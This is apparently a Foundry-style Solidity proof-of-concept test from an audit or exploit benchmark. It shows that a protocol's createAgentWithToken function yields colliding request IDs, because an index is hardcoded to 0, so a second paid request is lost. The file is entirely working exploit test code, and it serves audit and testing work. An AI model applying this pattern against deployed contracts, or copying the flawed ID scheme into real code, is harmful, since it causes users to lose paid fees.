// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal feeWallet = address(0xFEE);
    bytes32 internal constant PID = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(feeWallet);

        // Fund attacker and approve protocol
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        // First request
        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithToken(PID, prop, address(0), url1, address(mockToken));

        // Second request: same projectId, same proposal, different serverURL
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector, PID, prop, address(0), url2, address(mockToken)
        );
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(data);
        assertTrue(ok, "second createAgentWithToken reverted: projectId already exists");

        bytes32 req2 = abi.decode(ret, (bytes32));

        // Claimed overwrite: request IDs collide because index is hardcoded to 0
        assertEq(req1, req2, "requestIDs did not collide");

        // Only one request can be finalized; the other is lost despite fees paid
        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(PID, req1);
        assertTrue(accepted, "first request not accepted");

        // Attempting to finalize the second (same) request must fail as it is already picked up
        vm.prank(workerAddress);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, PID, req2)
        );
        assertFalse(ok2, "second request unexpectedly accepted");
    }
}
